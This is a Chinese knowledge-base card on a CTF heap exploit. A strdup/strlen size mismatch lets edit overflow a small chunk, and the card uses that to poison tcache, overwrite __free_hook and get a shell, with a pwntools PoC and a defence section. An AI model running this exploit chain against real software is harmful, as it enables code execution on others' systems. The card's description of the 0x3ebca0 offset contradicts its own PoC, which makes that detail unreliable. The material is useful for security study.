---
id: binary-pwn-heap-strdup-strlen-size-mismatch-edit-overflow-tcache-freehook
title: strdup 按 strlen 分配而 sizelist 记用户 size：edit 用大 size 写小 chunk 堆溢出，tcache 毒化 __free_hook
type: scenario
domain: binary
path: binary/pwn/heap
technique: strdup-strlen-size-mismatch-heap-overflow
tags:
- pwn
- heap
- strdup
- strlen
- size-mismatch
- heap-overflow
- tcache-poison
- free-hook
- glibc
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1102
  verified_at: '2026-12-13T01:46:05+08:00'
  notes: 已对照原文mips题与图3-4核对：add用strdup按strlen+1分配而sizelist记录用户size、edit按sizelist写导致堆溢出，机制与原文及exp一致（9个0xa0块unsorted泄露偏移0x3ebca0、tcache毒化free_hook）；__free_hook与safe-linking边界、原文未标注glibc版本均已注明；已精化malloc请求尺寸与chunk尺寸的表述。未执行PoC
url: /docs/binary/pwn/heap/binary-pwn-heap-strdup-strlen-size-mismatch-edit-overflow-tcache-freehook/
draft: false
kb_aliases:
- strdup 分配长度不一致
- sizelist 堆溢出
- strdup strlen 堆溢出
- 记录 size 大于实际分配
- strdup size mismatch heap overflow
---

## 一句话结论

add 把用户输入的 size 存进 `sizelist`，却用 `chunklist[idx] = strdup(s)` 按 `strlen(s)+1` 分配堆块；edit 又按 `sizelist[idx]` 的大 size 写入这个小 chunk——只要提交的字符串短于上报的 size 就形成堆溢出，可覆盖相邻块的 tcache fd 投毒到 `__free_hook`，写入 `system` 后 free 一个装 `/bin/sh` 的块即可 getshell。

## 原理

- `strdup(s)` 的实现是 `len = strlen(s) + 1; malloc(len); memcpy(new, s, len)`：实际分配大小只取决于字符串真实长度，与程序另外保存的“用户申请 size”无关。
- 漏洞程序在 add 中执行 `sizelist[4*idx] = size; chunklist[idx] = strdup(s);`——size 记的是用户输入（如 0xff），而 `strdup` 对短字符串（如 `"a"`）只分配 0x20 大小的 chunk。
- edit 中执行 `read(0, chunklist[idx], sizelist[idx])`，即向 0x20 的 chunk 写入最多 0xff 字节，越过 chunk 边界覆盖后续 chunk 的 header/数据。
- 利用上先用 show + unsorted bin 泄露 libc（示例先申请 9 个 malloc(0x90) 的块（chunk 0xa0），从高到低 free 8 个：tcache 填满后其中一块进入 unsorted bin，再 show 读 `main_arena` 指针），然后靠溢出改写已释放块的 tcache fd 指向 `__free_hook`；连续两次申请让第二次返回 `__free_hook`，分别写入 `/bin/sh` 和 `system`，最后 free 触发 `system("/bin/sh")`。
- 成立前提是 `__free_hook` 仍存在（glibc < 2.34）且 tcache 未被 safe-linking 加固（≤2.31 无需堆地址泄露；2.32+ 需先泄露 heap 或走其他链）；文章示例的 libc 偏移对应 2.31 一类环境，原文未显式标注 glibc 版本。

## 触发条件

- 菜单式堆题中 add 同时保存“用户 size”和 `strdup` 返回指针，edit 按保存的 size 写；
- 攻击者提交的字符串长度小于上报 size（最大可到 0xff），使 `strlen+1` 的分配远小于写入长度；
- 有 show/输出能力泄露 libc，或已有其他 libc 泄露；
- 目标 glibc 的 `__free_hook` 可写、tcache 无 safe-linking 或已取得堆地址。

## 利用步骤

1. 正常申请/释放若干同尺寸块，把一块送入 unsorted bin，用 show 读取 `main_arena` 指针计算 libc base。
2. 重新布置堆：申请一个块并把其字符串写成极短内容（如 `"a"`），使 strdup 实际只分配 0x20 级 chunk，但 sizelist 记录 0xff。
3. 再申请/释放相邻块，构造 tcache 链（LIFO 顺序可控）。
4. 用 edit 对该短块写入 `padding + p64(0) + p64(0x21) + p64(free_hook)`，溢出覆盖相邻空闲块的 tcache fd。
5. 连续 add 两次取回块，第二次落在 `__free_hook`，写入 `system`；另申请一块写入 `/bin/sh` 后 delete，触发 system。

## PoC

```python
# 省略菜单封装；关键步骤对应文章 exp
for i in range(9):
    add(i, 0xff, b'a' * (0x90 - 1))      # 上报 0xff，strdup 按 strlen+1=0x90 字节分配（chunk 0xa0）
for i in range(8, 0, -1):
    delete(i)                             # tcache 填满后其中一块进 unsorted bin
show(0)
libcbase = u64(p.recvuntil(b'\x7f')[-6:].ljust(8, b'\x00')) - 0x3ebca0

add(0, 0xff, b'a')                        # 短串：实际 malloc(2)，chunk 0x20；sizelist 仍记 0xff
add(1, 0xff, b'a')
add(2, 0xff, b'a')
delete(2); delete(1)                      # 构造 tcache 链
edit(0, b'a'*0x10 + p64(0) + p64(0x21) + p64(libcbase + libc.sym['__free_hook']))
add(0, 0xff, b'/bin/sh\x00')
add(1, 0xff, p64(libcbase + libc.sym['system']))
delete(0)                                 # system('/bin/sh')
```

说明：`0x3ebca0` 为文章所用 libc 的 `__free_hook` 偏移；实际需按目标 libc 调整。PoC 只演示核心错配与 tcache 毒化，完整堆布局见原文 exp。

## 变体与关联

- 同族错配：分配按记录 size、写入按 `strlen` 会形成 off-by-one（HackNote 型，见既有卡 `binary-pwn-heap-hacknote-offbyone-strlen-size-overlap-fastbin-malloc-hook-shellcode`）；本卡是反方向——分配按 strlen、写入按记录 size，溢出量可达上百字节。
- 变体：把 `strdup` 换成 `strndup(s, 0x100)`、`asprintf`、`getline` 等按实际内容长度分配的函数，而程序另存用户 size 时同样成立。
- 变体：无 show 时先用 House of Orange/FSOP 或 largebin 泄露 libc，再回到本链；高版本 glibc 可改打 `__malloc_hook`/FSOP/`exit_hook`。
- 关联：其他长度双算不一致卡（cJSON `\u` 转义按字符算长度、Base64 解码按输入长度 memcpy）本质相同：分配/校验用一种长度、写入用另一种长度。

## 检测与防御

- 审计：搜索 `strdup(`、`strndup(`、`asprintf(` 的使用，确认程序是否把用户输入的 size 单独保存并用于后续 `read`/`memcpy`；分配返回值与记录 size 必须绑定为同一来源。
- 代码修复：edit 的长度改用 `strlen(chunk)`/`strnlen` 或保存 `strdup` 实际分配长度；对输入强制执行 NUL 截断与长度校验。
- 利用侧检测：短字符串申请却出现大长度写入、tcache fd 指向 libc 区、`__free_hook` 被写等特征。
- 防护：升级 glibc（移除 `__free_hook`、启用 safe-linking）、开启 ASLR/FULL RELRO 只提高门槛，不修复长度错配本身。
